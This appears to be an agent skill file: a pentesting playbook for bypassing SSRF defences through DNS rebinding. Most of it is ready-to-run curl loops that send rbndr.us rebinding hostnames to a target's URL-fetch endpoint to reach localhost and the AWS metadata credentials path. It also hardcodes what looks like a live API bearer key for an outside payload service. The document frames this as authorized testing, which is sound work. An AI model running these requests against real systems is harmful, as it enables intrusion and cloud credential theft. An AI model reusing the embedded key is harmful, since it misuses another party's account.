---
name: dns-rebinding
description: "Bypass SSRF protections by exploiting DNS rebinding — where a hostname resolves to an allowed IP during validation but to an internal IP when the application makes the actual request."
---

## When to use

Use after loading the owning family playbook: [injection-ssrf](../../injection-ssrf/SKILL.md).
Apply when SSRF protections validate the hostname at resolution time but do not pin the resolved IP for the actual request.
Use after basic SSRF bypasses (IP notation, redirects) have failed due to DNS-level validation.
Relevant when the application fetches user-supplied URLs with a two-step resolve-then-fetch pattern.
Do not use when the application pins the IP from the validation step or uses a connect-through proxy.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- SSRF endpoint that accepts user-supplied URLs.
- Evidence that DNS-level validation is in place (e.g., 127.0.0.1 and internal IPs are blocked).
- A DNS rebinding service (rbndr.us, rebinder.it) or a controlled DNS server.
- Target internal IP to rebind to (127.0.0.1, 169.254.169.254, 10.x.x.x).
- TTL behaviour of the target's DNS resolver (cached vs uncached).
- Baseline response for a valid external URL.
- Evidence storage with redaction rules.
- A stable candidate ID and dedupe key.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world DNS rebinding payloads and SSRF bypass reports:

```bash
# Pull DNS rebinding payloads
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"DNS Rebinding","limit":5}'

# Pull SSRF protection bypass reports
curl -sS -X POST "https://hexbrainai.com/api/v1/find_bypasses" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"protection":"ssrf","limit":5}'
```

## Procedure

1. **Confirm SSRF endpoint exists.** Submit a URL pointing to an external callback and verify the server fetches it.
2. **Confirm IP-based blocking.** Submit `http://127.0.0.1/` and `http://169.254.169.254/` and confirm they are rejected.
3. **Set up rebinding hostname.** Use rbndr.us: `http://7f000001.PUBLIC_IP.rbndr.us/` alternates between 127.0.0.1 and your public IP.
4. **Submit rebinding URL.** Send the rebinding hostname to the SSRF endpoint and observe whether the response contains internal data.
5. **Retry with race timing.** DNS rebinding is probabilistic — repeat the request 5-10 times to hit the window where the second resolution returns the internal IP.
6. **Test TTL manipulation.** If you control the DNS server, set TTL=0 so the resolver must re-query on each request, maximising rebind success.
7. **Target AWS metadata.** Rebind to `169.254.169.254` and request `/latest/meta-data/iam/security-credentials/` to prove cloud credential access.
8. **Target internal services.** Rebind to known internal IPs (10.0.0.1, 172.16.0.1, 192.168.1.1) and probe common ports.
9. **Test with different protocols.** Try `http://`, `https://`, `gopher://` through the rebinding hostname.
10. **Run negative control.** Submit a hostname that always resolves to your external IP and confirm no internal data leaks.
11. **Check DNS caching.** Verify whether the application's resolver caches the first resolution or re-resolves for the fetch.
12. **Document the race window.** Record how many attempts were needed and the success rate.
13. **Assess impact.** Determine what internal resources are reachable and what data can be exfiltrated.
14. **Stop at proof.** Do not pivot into internal network exploitation beyond proving access.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Confirm external URL fetch (baseline)

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"url":"https://CALLBACK/baseline"}' \
  "https://TARGET/api/fetch"
```

### Confirm internal IP is blocked

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"url":"http://127.0.0.1/"}' \
  "https://TARGET/api/fetch"
```

### DNS rebinding via rbndr.us (127.0.0.1)

```bash
for i in $(seq 1 10); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -w "\nREQ:$i HTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
    -X POST -H "Content-Type: application/json" \
    -H "Authorization: Bearer TOKEN" \
    -d '{"url":"http://7f000001.YOURPUBLICIP.rbndr.us/"}' \
    "https://TARGET/api/fetch"
  sleep 0.5
done
```

### DNS rebinding targeting AWS metadata

```bash
for i in $(seq 1 10); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -w "\nREQ:$i HTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
    -X POST -H "Content-Type: application/json" \
    -H "Authorization: Bearer TOKEN" \
    -d '{"url":"http://a9fea9fe.YOURPUBLICIP.rbndr.us/latest/meta-data/"}' \
    "https://TARGET/api/fetch"
  sleep 0.5
done
```

## Evidence requirements

- Baseline showing external URL fetch succeeds and internal IP is blocked.
- DNS rebinding hostname and its resolution behaviour.
- Response containing internal data (metadata, internal page, service response).
- Number of attempts and success rate.
- Negative control with static external hostname.
- DNS TTL and resolver behaviour evidence.

## Outputs and hand-off

Produce a class-specific note with the rebinding hostname, target internal IP, success rate, and exfiltrated data.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md).

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings DNS Rebinding: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/DNS%20Rebinding
